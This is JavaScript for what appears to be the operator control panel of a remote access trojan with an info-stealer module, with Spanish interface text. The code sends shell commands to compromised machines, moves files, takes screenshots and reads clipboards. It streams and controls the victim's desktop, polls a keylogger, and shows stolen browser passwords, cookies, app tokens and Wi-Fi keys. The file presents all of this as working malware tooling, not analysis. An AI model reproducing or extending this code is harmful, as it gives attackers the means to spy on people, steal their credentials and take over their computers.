const sid = document.body.dataset.sid;
const $ = s => document.querySelector(s);
let ws, streaming = false, control = false;

document.querySelectorAll('.tab').forEach(t => t.onclick = () => {
  document.querySelectorAll('.tab').forEach(x => x.classList.remove('active'));
  t.classList.add('active');
  $('#tab-rat').classList.toggle('hidden', t.dataset.tab !== 'rat');
  $('#tab-stealer').classList.toggle('hidden', t.dataset.tab !== 'stealer');
  if (t.dataset.tab === 'stealer') loadSteal();
});

async function queue(type, cmd) {
  await fetch(`/api/session/${sid}/task`, {
    method: 'POST', headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({type, cmd})
  });
}
function send(o) { if (ws && ws.readyState === 1) ws.send(JSON.stringify(o)); }

$('#termform').onsubmit = e => {
  e.preventDefault();
  const cmd = $('#tcmd').value.trim();
  if (!cmd) return;
  queue($('#ttype').value, cmd);
  $('#tcmd').value = '';
};
$('#killform').onsubmit = e => { e.preventDefault(); queue('proc_kill', $('#killpid').value); };
$('#fileform').onsubmit = e => { e.preventDefault(); queue('listdir', $('#fpath').value || '.'); };
$('#upbtn').onclick = async () => {
  const f = $('#upfile').files[0];
  if (!f) return;
  const fd = new FormData(); fd.append('file', f);
  await fetch(`/api/session/${sid}/upload`, {method: 'POST', body: fd});
  $('#files').textContent = 'subiendo ' + f.name;
};
$('#dlbtn').onclick = () => { const p = $('#fpath').value; if (p) queue('file_get', p); };
document.querySelectorAll('[data-task]').forEach(b => b.onclick = () => queue(b.dataset.task, b.dataset.cmd || ''));

let seen = new Set();
async function pollTasks() {
  try {
    const r = await fetch(`/api/session/${sid}/tasks`);
    for (const t of (await r.json()).reverse()) {
      if (seen.has(t.id) || t.status !== 'done') continue;
      seen.add(t.id);
      if (t.type === 'file_get') {
        try {
          const j = JSON.parse(t.output);
          const a = document.createElement('a');
          a.href = 'data:application/octet-stream;base64,' + j.b64;
          a.download = j.name.split(/[\\/]/).pop();
          a.click();
        } catch (e) { $('#files').textContent = t.output; }
        continue;
      }
      const line = `\n$ ${t.type === 'shell' ? '' : 'ps> '}${t.cmd}\n${t.output}\n`;
      if (t.type === 'listproc') $('#proc').textContent = t.output;
      else if (t.type === 'listdir') $('#files').textContent = t.output;
      else if (['clip_get', 'wins_list', 'screenshot'].includes(t.type)) $('#tools').textContent = t.output;
      else { $('#term').textContent += line; $('#term').scrollTop = 1e9; }
    }
  } catch (e) {}
}
setInterval(pollTasks, 1500);

// keylogger
let kl = false;
$('#kltoggle').onclick = () => { kl = !kl; $('#kltoggle').textContent = kl ? 'stop' : 'start'; };
$('#klclear').onclick = () => { $('#keylog').textContent = ''; };
async function pollKeylog() {
  if (!kl) return;
  try {
    const r = await fetch(`/api/session/${sid}/keylog`);
    $('#keylog').textContent = (await r.json()).text;
    $('#keylog').scrollTop = 1e9;
  } catch (e) {}
}
setInterval(pollKeylog, 2000);

// remote desktop
$('#livebtn').onclick = () => {
  if (streaming) { send('stop'); streaming = false; $('#livebtn').textContent = 'stream'; return; }
  streaming = true; $('#livebtn').textContent = 'stop';
  ws = new WebSocket(`${location.protocol === 'https:' ? 'wss' : 'ws'}://${location.host}/ws/op/${sid}`);
  ws.onopen = () => ws.send('start');
  ws.onmessage = ev => {
    const m = JSON.parse(ev.data);
    if (m.type !== 'frame') return;
    const img = new Image();
    img.onload = () => { const c = $('#screen'); c.getContext('2d').drawImage(img, 0, 0, c.width, c.height); };
    img.src = 'data:image/jpeg;base64,' + m.data;
  };
  ws.onclose = () => { streaming = false; $('#livebtn').textContent = 'stream'; };
};
$('#ctrlbtn').onclick = () => { control = !control; $('#ctrlbtn').textContent = control ? 'control ON' : 'control'; };

const cv = $('#screen');
let lastMove = 0;
cv.addEventListener('mousemove', e => {
  if (!control || !streaming) return;
  const now = Date.now();
  if (now - lastMove < 33) return;
  lastMove = now;
  const r = cv.getBoundingClientRect();
  send({t: 'mouse', x: (e.clientX - r.left) / r.width, y: (e.clientY - r.top) / r.height});
});
cv.addEventListener('mousedown', e => { if (control) { cv.focus(); send({t: 'click', b: e.button}); } });
cv.addEventListener('contextmenu', e => e.preventDefault());
cv.addEventListener('wheel', e => { if (control) { e.preventDefault(); send({t: 'wheel', d: e.deltaY > 0 ? -1 : 1}); } }, {passive: false});
document.addEventListener('keydown', e => {
  if (!control || !streaming) return;
  if (['INPUT', 'TEXTAREA', 'SELECT'].includes(document.activeElement.tagName)) return;
  e.preventDefault();
  send({t: 'key', vk: e.keyCode});
});

// stealer
$('#stealbtn').onclick = () => { queue('steal', ''); $('#stealstate').textContent = 'ejecutando...'; setTimeout(loadSteal, 4000); };
function table(box, rows, cols) {
  if (!rows || !rows.length) { box.innerHTML = '<p class="muted">vacio</p>'; return; }
  const t = document.createElement('table');
  t.innerHTML = rows.map(r => '<tr>' + cols.map(c => `<td>${(r[c] ?? '')}</td>`).join('') + '</tr>').join('');
  box.innerHTML = ''; box.appendChild(t);
}
async function loadSteal() {
  const dumps = await (await fetch(`/api/session/${sid}/steal`)).json();
  $('#stealstate').textContent = dumps.length ? `${dumps.length} dump(s)` : 'sin datos';
  const g = k => dumps.filter(d => d.kind === k).flatMap(d => d.data.items || []);
  table($('#s-pass'), g('browsers'), ['url', 'user', 'pass']);
  table($('#s-cookie'), g('cookies'), ['host', 'name', 'value']);
  table($('#s-token'), g('tokens'), ['app', 'token']);
  table($('#s-wifi'), g('wifi'), ['ssid', 'key']);
  table($('#s-system'), g('system'), ['k', 'v']);
}
